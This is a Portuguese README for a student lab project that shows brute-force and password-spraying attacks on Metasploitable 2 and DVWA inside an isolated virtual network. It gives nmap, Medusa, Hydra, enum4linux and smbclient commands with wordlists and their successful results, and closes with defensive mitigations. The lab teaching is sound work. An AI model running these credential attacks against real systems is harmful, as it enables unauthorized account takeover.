# Ataques de Brute Force e Password Spraying em Ambiente Controlado (Kali Linux + Medusa + Hydra)

Projeto prático desenvolvido para o desafio da **DIO** (*Digital Innovation One*), simulando ataques de força bruta e *password spraying* contra serviços vulneráveis em laboratório isolado, com validação de acessos, análise de tráfego HTTP e recomendações de defesa (*Blue Team*).

> **Aviso Ético:** Todos os testes e comandos documentados neste repositório foram executados exclusivamente em ambiente de laboratório isolado (máquinas virtuais próprias em rede *Host-Only*), com fins estritamente educacionais. Nunca execute ataques contra sistemas sem autorização formal.

---

## Sumário

- [Objetivo do Projeto](#objetivo-do-projeto)
- [Ambiente e Topologia](#ambiente-e-topologia)
- [Reconhecimento Inicial (Nmap)](#reconhecimento-inicial-nmap)
- [Cenário 1 — Brute Force em Servidor FTP com Medusa](#cenário-1--brute-force-em-servidor-ftp-com-medusa)
- [Cenário 2 — Brute Force em Formulário Web (DVWA) com DevTools e Hydra](#cenário-2--brute-force-em-formulário-web-dvwa-com-devtools-e-hydra)
- [Cenário 3 — Ataque em Cadeia: Enumeração SMB, Password Spraying e `smbclient`](#cenário-3--ataque-em-cadeia-enumeração-smb-password-spraying-e-smbclient)
- [Medidas de Mitigação e Defesa (Blue Team)](#medidas-de-mitigação-e-defesa-blue-team)
- [Estrutura do Repositório](#estrutura-do-repositório)
- [Referências](#referências)

---

## Objetivo do Projeto

- Compreender na prática como funcionam ataques de **dicionário / força bruta** e **password spraying** em diferentes protocolos (`FTP`, `HTTP` e `SMB`).
- Utilizar ferramentas do **Kali Linux** (`nmap`, `medusa`, `hydra`, `enum4linux`, `smbclient`) para auditoria de credenciais em ambiente controlado.
- Analisar o comportamento real das respostas de servidor (como redirecionamentos HTTP `302` e sessões anônimas SMB) para evitar falsos positivos.
- Propor medidas práticas de proteção para reduzir o risco de comprometimento de credenciais.

---

## Ambiente e Topologia

O laboratório foi montado no **VirtualBox** com duas máquinas virtuais conectadas em **rede interna (*Host-Only*)**:

| Papel | Sistema | Função no Laboratório | IP na Rede *Host-Only* |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | Execução de enumeração, brute force e validação | Sub-rede `192.168.56.0/24` |
| **Alvo** | Metasploitable 2 (+ DVWA) | Serviços vulneráveis (`vsftpd`, DVWA/Apache, Samba) | `192.168.56.102` |

---

## Reconhecimento Inicial (Nmap)

Antes de testar credenciais, foi feita a varredura de portas e versões de serviços (`-sS -sV`) no alvo:

```bash
sudo nmap -sS -sV 192.168.56.102
```

Entre as portas identificadas, destacaram-se os serviços usados nos três cenários:
- **`21/tcp` (`ftp`)** — `vsftpd 2.3.4`
- **`80/tcp` (`http`)** — `Apache httpd 2.2.8` (hospedando o **DVWA**)
- **`139/tcp` e `445/tcp` (`netbios-ssn`)** — `Samba smbd 3.X - 4.X` (`WORKGROUP`)

![Varredura Nmap no Metasploitable](images/01-nmap-portas-abertas.png)

---

## Cenário 1 — Brute Force em Servidor FTP com Medusa

### 1. Preparação das wordlists
Criação de listas enxutas de usuários e senhas (um item por linha — o Medusa não interpreta vírgulas como separador):

```bash
echo -e "admin\nmsfadmin\nuser\nusuario.admin" > users.txt
echo -e "admin\nmsfadmin\n123456\nusuario.admin" > passwords.txt
```

### 2. Ataque com Medusa (`-M ftp`)
```bash
medusa -h 192.168.56.102 -U users.txt -P passwords.txt -M ftp
```

* **Resultado obtido:** `User: msfadmin Password: msfadmin [SUCCESS]`

![Medusa encontrando credencial no FTP](images/02-medusa-ftp-success.png)

### 3. Validação do acesso
Teste manual de autenticação no serviço FTP com a credencial descoberta:

```bash
ftp 192.168.56.102
```

* **Validação:** `230 Login successful.`

![Validação de acesso no FTP](images/03-ftp-login-validado.png)

---

## Cenário 2 — Brute Force em Formulário Web (DVWA) com DevTools e Hydra

### 1. Inspeção do formulário na aba *Network* (DevTools)
Antes de automatizar tentativas em um formulário HTML, é necessário identificar o endpoint, o método HTTP, os campos enviados e o comportamento da resposta. Ao testar um login aleatório em `http://192.168.56.102/dvwa/login.php`:

- **Método e caminho:** `POST /dvwa/login.php`
- **Status HTTP:** `302` (redirecionamento para `login.php` quando falha e para `index.php` quando acerta)
- **Campos do formulário (*Form Data*):** `username`, `password` e `Login=Login`
- **Mensagem exibida na falha:** `Login failed`

![Inspeção do Form Data no DevTools](images/04-dvwa-network-form-data.png)
![Status 302 e resposta Login failed no DevTools](images/05-dvwa-network-302-erro.png)

> **Observação técnica importante (Medusa vs. Hydra neste cenário):**
> - Durante os testes no Kali com o **Medusa v2.3**, o módulo `http` (`http.mod`) aceita apenas opções de autenticação HTTP (`BASIC`/`DIGEST`/`NTLM`) e ignora parâmetros de formulário HTML (gerando falsos positivos se usado em formulários).
> - Já o módulo `web-form` (`web-form.mod`) não acompanha redirecionamentos HTTP `302`, encerrando com `error code 302` ao receber a resposta do `/dvwa/login.php`.
> - Por isso, para validar o ataque real sem falsos positivos direto na tela inicial `/dvwa/login.php`, foi utilizado o **THC-Hydra** com `http-post-form` verificando o redirecionamento de sucesso (`S=index.php`).

### 2. Preparação das wordlists
```bash
echo -e "admin\nmsfadmin\nuser\nusuario.admin" > users.txt
echo -e "admin\nmsfadmin\n123456\nusuario.admin\npassword" > passwords.txt
```

### 3. Ataque com Hydra (`http-post-form`)
```bash
hydra -L users.txt -P passwords.txt 192.168.56.102 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:S=index.php" -t 4 -V
```

* **Resultado obtido:** `login: admin   password: password` (`1 valid password found`, sem falsos positivos nas outras 19 tentativas).

![Hydra encontrando login válido no DVWA](images/06-hydra-dvwa-success.png)

### 4. Validação no navegador
Acesso confirmado em `http://192.168.56.102/dvwa/index.php` com `admin` / `password` (`You have logged in as 'admin'`).

![Login validado no DVWA](images/07-dvwa-login-validado.png)

---

## Cenário 3 — Ataque em Cadeia: Enumeração SMB, Password Spraying e `smbclient`

Em um **ataque em cadeia**, a saída de uma etapa alimenta a próxima: primeiro enumeramos informações via SMB sem senha (*null session*), depois aplicamos *password spraying* (poucas senhas comuns contra vários usuários para evitar bloqueio de contas) e por fim validamos o acesso aos compartilhamentos.

### 1. Enumeração SMB com `enum4linux`
```bash
enum4linux -a 192.168.56.102 | tee enum4_output.txt
```

* **Descoberta:** o servidor permitiu conexão anônima (`username '', password ''`) no grupo `WORKGROUP`, expondo informações de rede, usuários e grupos locais.

![Enumeração SMB com enum4linux](images/08-enum4linux-null-session.png)

### 2. Listas enxutas para Password Spraying
```bash
echo -e "msfadmin\nuser\nservice\nadmin" > users.txt
echo -e "123456\nadmin\npassword\nmsfadmin\nPassword123" > senha_spray.txt
```

### 3. Password Spraying com Medusa (`-M smbnt`)
```bash
medusa -h 192.168.56.102 -U users.txt -P senha_spray.txt -M smbnt -t 2 -T 50
```

* **Flags utilizadas:** `-t 2` limita a 2 conexões simultâneas no alvo para reduzir ruído e risco de bloqueio; `-T 50` define o limite paralelo de hosts.
* **Resultado obtido:** `User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`

![Password Spraying no SMB com Medusa](images/09-medusa-smbnt-password-spraying.png)

### 4. Listagem e acesso aos compartilhamentos com `smbclient`
Primeiro, listagem dos compartilhamentos disponíveis com o usuário descoberto:

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

Foram listados compartilhamentos de disco como `tmp`, `opt` e `msfadmin` (além de `print$`, `IPC$` e `ADMIN$`).

![Listagem de compartilhamentos SMB](images/10-smbclient-compartilhamentos.png)

Em seguida, conexão validada no compartilhamento `tmp`:

```bash
smbclient //192.168.56.102/tmp -U msfadmin
```

* **Validação:** acesso liberado no prompt interativo `smb: \>`.

![Acesso validado ao compartilhamento tmp via smbclient](images/11-smbclient-tmp-acesso.png)

---

## Medidas de Mitigação e Defesa (Blue Team)

Para reduzir o risco dos ataques simulados neste laboratório, recomendam-se os seguintes controles:

1. **Contra Brute Force e Dicionário (FTP e Web):**
   - Aplicar **Rate Limiting** (limitar requisições de login por IP/usuário por minuto) e **Account Lockout** temporário após falhas consecutivas.
   - Exigir **MFA** (autenticação multifator) e proibir senhas padrão ou fracas (`admin`, `123456`, `password`, nome do usuário).
   - Substituir protocolos em texto claro por alternativas criptografadas (**HTTPS/TLS** em formulários web e **SFTP/FTPS** no lugar de FTP puro).
   - Utilizar proteção contra automação em logins públicos (como **CAPTCHA** após falhas seguidas).
2. **Contra Enumeração SMB e Password Spraying:**
   - Desabilitar **sessões anônimas / *null sessions*** no Samba/SMB e restringir o acesso às portas `139` e `445` apenas a redes confiáveis.
   - Aplicar o **princípio do menor privilégio** nas permissões de compartilhamentos de rede (`tmp`, diretórios de usuários e compartilhamentos administrativos).
   - Configurar listas de **senhas banidas** (*banned passwords*) e monitorar no **SIEM** múltiplas falhas de login distribuídas entre diferentes contas em curtos intervalos.

---

## Estrutura do Repositório

```text
.
├── README.md
├── images/
│   ├── 01-nmap-portas-abertas.png
│   ├── 02-medusa-ftp-success.png
│   ├── 03-ftp-login-validado.png
│   ├── 04-dvwa-network-form-data.png
│   ├── 05-dvwa-network-302-erro.png
│   ├── 06-hydra-dvwa-success.png
│   ├── 07-dvwa-login-validado.png
│   ├── 08-enum4linux-null-session.png
│   ├── 09-medusa-smbnt-password-spraying.png
│   ├── 10-smbclient-compartilhamentos.png
│   └── 11-smbclient-tmp-acesso.png
└── wordlists/
    ├── users-ftp-dvwa.txt
    ├── passwords-dvwa.txt
    ├── users-smb.txt
    └── senha_spray.txt
```

---

## Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação Oficial (Foofus Networks)](http://foofus.net/goons/jmk/medusa/medusa.html)
- [THC-Hydra — Repositório Oficial](https://github.com/vanhauser-thc/thc-hydra)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap — Manual Oficial](https://nmap.org/book/man.html)
